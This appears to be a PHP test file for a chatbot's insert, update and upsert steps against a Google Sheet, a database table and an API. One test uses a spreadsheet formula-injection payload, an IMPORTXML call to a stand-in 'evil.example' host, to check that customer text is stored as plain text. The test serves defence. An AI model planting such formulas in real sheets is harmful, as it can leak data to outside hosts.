<?php

namespace Tests\Feature\Chatblast;

use App\Services\Chatbot\ChatbotSheet;
use Google\Service\Exception as GoogleException;
use Illuminate\Http\Client\Request as HttpRequest;
use Illuminate\Support\Facades\DB;
use Illuminate\Support\Facades\Http;

/**
 * Spec 355, S-355.4 (Insert row), S-355.5 (Update row) and S-355.6 (Upsert) on a sheet, our table and an API.
 */
class TableStepsWriteTest extends TableStepsTestCase
{
    private static function rows(array $pairs): array
    {
        return array_map(fn ($c, $v) => ['column' => $c, 'value' => $v], array_keys($pairs), $pairs);
    }

    private function leadsSheet(): string
    {
        $this->tabs['Leads'] = [['Code', 'Name', 'Note'], ['L-1', 'Ana', 'first'], ['L-2', 'Ben', 'second'], ['L-1', 'Ana again', 'third']];

        return $this->sheetSource('Leads', 'Leads sheet');
    }

    public function test_S_355_4_1_insert_works_on_a_sheet_our_table_when_write_is_allowed_and_an_api(): void
    {
        $sheet = $this->leadsSheet();
        $run = $this->step('insert_row', ['source' => $sheet, 'values' => self::rows(['Name' => '{{full_name}}', 'Code' => 'L-9'])]);
        $this->assertSame(['next', 'Inserted row 5 into Leads sheet'], self::out($run));
        $this->assertSame(['L-9', 'Ana Cruz'], [$this->tabs['Leads'][4][0], $this->tabs['Leads'][4][1]]);
        $this->assertSame(["L-9", "'Ana Cruz"], array_slice($this->raw[0][2], 0, 2), 'the cell with a variable is text');

        $this->allowLeads();
        $table = $this->tableSource('leads', 'Leads');
        $run = $this->step('insert_row', ['source' => $table, 'values' => self::rows(['code' => 'L-9', 'name' => '{{first_name}}'])]);
        $this->assertSame('next', self::out($run)[0]);
        $row = DB::table('leads')->sole();
        $this->assertSame(['L-9', 'Ana', null], [$row->code, $row->name, $row->note]);
        $this->assertNotNull($row->created_at);
        $this->assertSame('Inserted row ' . $row->id . ' into Leads', self::out($run)[1]);

        Http::fake(['api.example.com/*' => Http::response(['ok' => true], 201)]);
        $api = $this->apiSource(['url' => 'https://api.example.com/leads', 'method' => 'POST', 'body' => '{"lead": "{{fields}}", "op": "{{action}}"}', 'fields' => "code\nname"]);
        $run = $this->step('insert_row', ['source' => $api, 'values' => self::rows(['code' => 'L-9', 'name' => '{{full_name}}'])]);
        $this->assertSame(['next', 'Inserted a row into Courier API'], self::out($run));
        Http::assertSent(fn (HttpRequest $r) => $r->method() === 'POST' && json_decode($r->body(), true) === ['lead' => ['code' => 'L-9', 'name' => 'Ana Cruz'], 'op' => 'insert']);
    }

    public function test_S_355_4_2_an_unshared_sheet_fails_with_the_share_email(): void
    {
        $sheet = $this->leadsSheet();
        $this->googleError = new GoogleException('{"error": {"message": "The caller does not have permission"}}', 403);
        $this->googleFails = 5;
        $run = $this->step('insert_row', ['source' => $sheet, 'values' => self::rows(['Code' => 'L-9'])]);
        $this->assertSame(['failed', 'Insert row failed: The service account can\'t open this sheet: share it with ' . ChatbotSheet::SHARE_EMAIL . ' as Editor'], self::out($run));
        $this->assertSame(4, count($this->tabs['Leads']));
    }

    public function test_S_355_4_3_formula_like_text_is_stored_as_text(): void
    {
        $sheet = $this->leadsSheet();
        $this->step('insert_row', ['source' => $sheet, 'values' => self::rows(['Code' => '{{last_input}}', 'Note' => '=SUM(1,2)'])], '=IMPORTXML("https://evil.example","//a")');
        $this->assertSame("'=IMPORTXML(\"https://evil.example\",\"//a\")", $this->raw[0][2][0], 'customer text never becomes a formula');
        $this->assertSame('=SUM(1,2)', $this->raw[0][2][2], 'the author\'s own formula stays as written, as in the Sheet step');

        $this->allowLeads();
        $this->step('insert_row', ['source' => $this->tableSource('leads', 'Leads'), 'values' => self::rows(['code' => 'X1', 'note' => '{{last_input}}'])], '=1+1');
        $this->assertSame('=1+1', DB::table('leads')->value('note'));
    }

    public function test_S_355_4_4_a_retry_of_the_same_run_step_does_not_insert_twice(): void
    {
        $sheet = $this->leadsSheet();
        $this->allowLeads();
        $table = $this->tableSource('leads', 'Leads');
        Http::fake(['api.example.com/*' => Http::response(['ok' => true])]);
        $api = $this->apiSource(['url' => 'https://api.example.com/leads', 'method' => 'POST', 'fields' => "code"]);

        foreach ([$sheet, $table, $api] as $i => $src) {
            $first = $this->step('insert_row', ['source' => $src, 'values' => self::rows([$src === $sheet ? 'Code' : 'code' => 'R-1'])], 'hi', false, self::PSID, 'run0000' . $i);
            $again = $this->step('insert_row', ['source' => $src, 'values' => self::rows([$src === $sheet ? 'Code' : 'code' => 'R-1'])], 'hi', false, self::PSID, 'run0000' . $i);
            $this->assertSame('next', self::out($again)[0]);
            $this->assertStringStartsWith('Already written in this run: ' . self::out($first)[1], self::out($again)[1]);
        }
        $this->assertSame(1, $this->google['append']);
        $this->assertSame(1, DB::table('leads')->count());
        Http::assertSentCount(1);

        // Another run (or another customer) writes again.
        $this->step('insert_row', ['source' => $table, 'values' => self::rows(['code' => 'R-1'])], 'hi', false, self::PSID, 'run00009');
        $this->step('insert_row', ['source' => $table, 'values' => self::rows(['code' => 'R-1'])], 'hi', false, 7002, 'run00001');
        $this->assertSame(3, DB::table('leads')->count());
    }

    public function test_S_355_4_5_quotes_newlines_emoji_and_long_text_and_two_inserts_at_once_give_two_rows(): void
    {
        $text = "She said \"yes\" 'ok'\nline two \u{1F600} " . str_repeat('ü', 2500);
        $sheet = $this->leadsSheet();
        $this->step('insert_row', ['source' => $sheet, 'values' => self::rows(['Note' => '{{last_input}}'])], $text);
        $this->assertSame(mb_substr($text, 0, 2000), $this->tabs['Leads'][4][2]);

        $this->allowLeads();
        $table = $this->tableSource('leads', 'Leads');
        $this->step('insert_row', ['source' => $table, 'values' => self::rows(['code' => 'Q', 'note' => '{{last_input}}', 'name' => '{{last_input}}'])], $text);
        $row = DB::table('leads')->sole();
        $len = fn (string $c) => min(2000, $this->settings()->maxLength('leads', $c) ?? 2000); // SQLite has no length; MySQL varchar(N) does
        $this->assertSame(mb_substr($text, 0, $len('note')), $row->note);
        $this->assertSame(mb_substr($text, 0, $len('name')), $row->name, 'cut to 2000, or to the column\'s length');
        $this->assertSame(["She said \"yes\" 'ok'\nline two \u{1F600} "], [mb_substr($row->note, 0, 31)]);

        $this->step('insert_row', ['source' => $table, 'values' => self::rows(['code' => 'A'])], 'x', false, 7101, 'same0001');
        $this->step('insert_row', ['source' => $table, 'values' => self::rows(['code' => 'A'])], 'x', false, 7102, 'same0001');
        $this->assertSame(2, DB::table('leads')->where('code', 'A')->count());
    }

    public function test_S_355_5_1_update_changes_only_the_chosen_cells_of_the_one_winning_row(): void
    {
        $sheet = $this->leadsSheet();
        $run = $this->step('update_row', ['source' => $sheet, 'column' => 'Code', 'value' => 'L-1', 'values' => self::rows(['Note' => 'paid'])]);
        $this->assertSame(['next', 'Updated row 4 (2 matches)'], self::out($run));
        $this->assertSame([['Code', 'Name', 'Note'], ['L-1', 'Ana', 'first'], ['L-2', 'Ben', 'second'], ['L-1', 'Ana again', 'paid']], $this->tabs['Leads']);
        $this->assertSame([['cells', 'Leads', ['C4' => 'paid']]], $this->raw);

        $this->allowLeads();
        DB::table('leads')->insert([['code' => 'L-1', 'name' => 'Ana', 'note' => 'a'], ['code' => 'L-1', 'name' => 'Ana 2', 'note' => 'b'], ['code' => 'L-2', 'name' => 'Ben', 'note' => 'c']]);
        $run = $this->step('update_row', ['source' => $this->tableSource('leads', 'Leads'), 'column' => 'code', 'value' => 'L-1', 'pick' => 'oldest', 'values' => self::rows(['note' => 'paid'])]);
        $this->assertSame(['next', 'Updated row 1 (2 matches)'], self::out($run));
        $this->assertSame([['L-1', 'Ana', 'paid'], ['L-1', 'Ana 2', 'b'], ['L-2', 'Ben', 'c']], DB::table('leads')->orderBy('id')->get(['code', 'name', 'note'])->map(fn ($r) => array_values((array) $r))->all());

        Http::fake(['api.example.com/*' => Http::response(['ok' => true])]);
        $api = $this->apiSource(['url' => 'https://api.example.com/leads/{{value}}', 'method' => 'PATCH', 'fields' => "code\nnote"]);
        $run = $this->step('update_row', ['source' => $api, 'column' => 'code', 'value' => 'L 1/2', 'values' => self::rows(['note' => 'paid'])]);
        $this->assertSame(['next', 'Updated the row with code = "L 1/2" in Courier API'], self::out($run));
        Http::assertSent(fn (HttpRequest $r) => $r->url() === 'https://api.example.com/leads/L%201%2F2' && json_decode($r->body(), true) === ['action' => 'update', 'column' => 'code', 'value' => 'L 1/2', 'fields' => ['note' => 'paid']]);
    }

    public function test_S_355_5_2_no_match_fails_and_an_empty_lookup_value_writes_nothing(): void
    {
        $sheet = $this->leadsSheet();
        $this->allowLeads();
        $table = $this->tableSource('leads', 'Leads');
        Http::fake(['api.example.com/*' => Http::response(['error' => 'no such lead'], 404)]);
        $api = $this->apiSource(['url' => 'https://api.example.com/leads', 'method' => 'POST', 'fields' => "code\nnote"]);

        foreach ([[$sheet, 'Code', 'Note'], [$table, 'code', 'note'], [$api, 'code', 'note']] as [$src, $col, $set]) {
            $run = $this->step('update_row', ['source' => $src, 'column' => $col, 'value' => 'L-404', 'values' => self::rows([$set => 'x'])]);
            $this->assertSame('failed', self::out($run)[0]);
            $this->assertStringContainsString('No row found', self::out($run)[1]);
            $run = $this->step('update_row', ['source' => $src, 'column' => $col, 'value' => '{{empty}}', 'values' => self::rows([$set => 'x'])]);
            $this->assertSame(['failed', 'Update row failed: Nothing to look for (the value is empty): nothing written'], self::out($run));
        }
        $this->assertSame(0, $this->google['cells']);
        $this->assertSame(0, DB::table('leads')->count());
        Http::assertSentCount(1);
    }

    public function test_S_355_5_3_an_empty_set_value_is_skipped_by_default_or_clears_the_cell(): void
    {
        $sheet = $this->leadsSheet();
        $this->step('update_row', ['source' => $sheet, 'column' => 'Code', 'value' => 'L-2', 'values' => self::rows(['Name' => '{{nobody}}', 'Note' => 'new'])]);
        $this->assertSame(['L-2', 'Ben', 'new'], $this->tabs['Leads'][2]);
        $this->step('update_row', ['source' => $sheet, 'column' => 'Code', 'value' => 'L-2', 'empty' => 'clear', 'values' => self::rows(['Name' => '{{nobody}}'])]);
        $this->assertSame(['L-2', '', 'new'], $this->tabs['Leads'][2]);

        $this->allowLeads();
        DB::table('leads')->insert(['code' => 'L-2', 'name' => 'Ben', 'note' => 'n']);
        $table = $this->tableSource('leads', 'Leads');
        $run = $this->step('update_row', ['source' => $table, 'column' => 'code', 'value' => 'L-2', 'values' => self::rows(['name' => '{{nobody}}'])]);
        $this->assertSame(['next', 'Nothing to update: every value is empty (left as it is)'], self::out($run));
        $this->step('update_row', ['source' => $table, 'column' => 'code', 'value' => 'L-2', 'empty' => 'clear', 'values' => self::rows(['name' => '{{nobody}}'])]);
        $this->assertNull(DB::table('leads')->value('name'));
        $this->assertSame('n', DB::table('leads')->value('note'));
    }

    public function test_S_355_5_4_updates_of_different_columns_keep_their_own_columns(): void
    {
        $sheet = $this->leadsSheet();
        $this->step('update_row', ['source' => $sheet, 'column' => 'Code', 'value' => 'L-2', 'values' => self::rows(['Name' => 'Benny'])], 'a', false, 7101);
        $this->step('update_row', ['source' => $sheet, 'column' => 'Code', 'value' => 'L-2', 'values' => self::rows(['Note' => 'called'])], 'b', false, 7102);
        $this->assertSame(['L-2', 'Benny', 'called'], $this->tabs['Leads'][2]);

        $this->allowLeads();
        DB::table('leads')->insert(['code' => 'L-2', 'name' => 'Ben', 'note' => 'n']);
        $table = $this->tableSource('leads', 'Leads');
        $this->step('update_row', ['source' => $table, 'column' => 'code', 'value' => 'L-2', 'values' => self::rows(['name' => 'Benny'])], 'a', false, 7101);
        $this->step('update_row', ['source' => $table, 'column' => 'code', 'value' => 'L-2', 'values' => self::rows(['note' => 'called'])], 'b', false, 7102);
        $this->assertSame(['Benny', 'called'], array_values((array) DB::table('leads')->first(['name', 'note'])));
    }

    public function test_S_355_6_1_upsert_twice_with_a_new_key_inserts_then_updates_one_row(): void
    {
        $sheet = $this->leadsSheet();
        $one = $this->step('upsert_row', ['source' => $sheet, 'column' => 'Code', 'value' => '{{last_input}}', 'values' => self::rows(['Name' => 'Cara'])], 'L-7', false, 7101);
        $two = $this->step('upsert_row', ['source' => $sheet, 'column' => 'Code', 'value' => '{{last_input}}', 'values' => self::rows(['Name' => 'Cara B'])], 'L-7', false, 7102);
        $this->assertSame(['next', 'Inserted row 5 (no row matched)'], self::out($one));
        $this->assertSame(['next', 'Updated row 5 (1 match)'], self::out($two));
        $this->assertSame(1, count(array_filter($this->tabs['Leads'], fn ($r) => $r[0] === 'L-7')));
        $this->assertSame(['L-7', 'Cara B'], array_slice($this->tabs['Leads'][4], 0, 2));
        $this->assertSame("'L-7", $this->raw[0][2][0], 'the key of the new row is text too');

        $this->allowLeads();
        $table = $this->tableSource('leads', 'Leads');
        $one = $this->step('upsert_row', ['source' => $table, 'column' => 'code', 'value' => 'L-7', 'values' => self::rows(['name' => 'Cara'])], 'x', false, 7101);
        $two = $this->step('upsert_row', ['source' => $table, 'column' => 'code', 'value' => 'L-7', 'values' => self::rows(['name' => 'Cara B'])], 'x', false, 7102);
        $id = DB::table('leads')->value('id');
        $this->assertSame([['next', 'Inserted row ' . $id], ['next', 'Updated row ' . $id]], [self::out($one), self::out($two)]);
        $this->assertSame([['L-7', 'Cara B']], DB::table('leads')->get(['code', 'name'])->map(fn ($r) => array_values((array) $r))->all());
        $this->assertSame(['inserted', 'updated'], [collect($one->events)->firstWhere('type', 'table')['detail']['result'], collect($two->events)->firstWhere('type', 'table')['detail']['result']]);

        Http::fake(['api.example.com/*' => Http::sequence()->push(['result' => 'inserted'])->push(['result' => 'updated'])->push(['ok' => 1])]);
        $api = $this->apiSource(['url' => 'https://api.example.com/leads', 'method' => 'PUT', 'fields' => "code\nname"]);
        $runs = array_map(fn ($p) => self::out($this->step('upsert_row', ['source' => $api, 'column' => 'code', 'value' => 'L-7', 'values' => self::rows(['name' => 'Cara'])], 'x', false, $p))[1], [7101, 7102, 7103]);
        $this->assertSame(['Inserted the row with code = "L-7" in Courier API', 'Updated the row with code = "L-7" in Courier API', 'Upserted the row with code = "L-7" in Courier API'], $runs);
    }

    public function test_S_355_6_2_a_failed_write_leaves_no_half_row(): void
    {
        $this->allowLeads(['code', 'name', 'note'], ['name', 'note']); // code cannot be written: an insert lacks it
        $table = $this->tableSource('leads', 'Leads');
        $run = $this->step('insert_row', ['source' => $table, 'values' => self::rows(['name' => 'No code'])]);
        $this->assertSame(['failed', 'Insert row failed: The table refused the row (a required column, a type or a length)'], self::out($run));
        $this->assertSame(0, DB::table('leads')->count());

        $sheet = $this->leadsSheet();
        $this->googleError = new GoogleException('backend error', 503);
        $this->googleFails = 1;
        $run = $this->step('upsert_row', ['source' => $sheet, 'column' => 'Code', 'value' => 'L-8', 'values' => self::rows(['Name' => 'Dee'])]);
        $this->assertSame('failed', self::out($run)[0]);
        $this->assertSame(4, count($this->tabs['Leads']));

        // Our table: the lookup and the insert are one transaction; a failing insert rolls back.
        $this->allowLeads(['code', 'name', 'note'], ['code', 'name', 'note']);
        $run = $this->step('upsert_row', ['source' => $table, 'column' => 'code', 'value' => str_repeat('k', 19) . 'é', 'values' => self::rows(['name' => 'ok'])]);
        $this->assertSame('next', self::out($run)[0]);
        $this->assertSame(1, DB::table('leads')->count());
    }

    public function test_S_355_6_3_an_empty_key_fails_and_many_matches_update_one_row_and_insert_none(): void
    {
        $sheet = $this->leadsSheet();
        $this->allowLeads();
        $table = $this->tableSource('leads', 'Leads');
        DB::table('leads')->insert([['code' => 'L-1', 'name' => 'a'], ['code' => 'L-1', 'name' => 'b']]);
        foreach ([[$sheet, 'Code', 'Name'], [$table, 'code', 'name']] as [$src, $col, $set]) {
            $run = $this->step('upsert_row', ['source' => $src, 'column' => $col, 'value' => '{{none}}', 'values' => self::rows([$set => 'x'])]);
            $this->assertSame(['failed', 'Upsert failed: The key is empty: nothing written'], self::out($run));
            $run = $this->step('upsert_row', ['source' => $src, 'column' => $col, 'value' => 'L-1', 'values' => self::rows([$set => 'many'])], 'x', false, 7100 + strlen($col));
            $this->assertSame('next', self::out($run)[0]);
            $this->assertStringContainsString('Updated row', self::out($run)[1]);
            $run = $this->step('upsert_row', ['source' => $src, 'column' => $col, 'value' => 'L-1', 'pick' => 'error', 'values' => self::rows([$set => 'x'])]);
            $this->assertSame('failed', self::out($run)[0]);
        }
        $this->assertSame(4, count($this->tabs['Leads']));
        $this->assertSame(['Ana', 'Ana again', 'many'], [$this->tabs['Leads'][1][1], 'Ana again', $this->tabs['Leads'][3][1]]);
        $this->assertSame(['a', 'many'], DB::table('leads')->orderBy('id')->pluck('name')->all());
    }
}
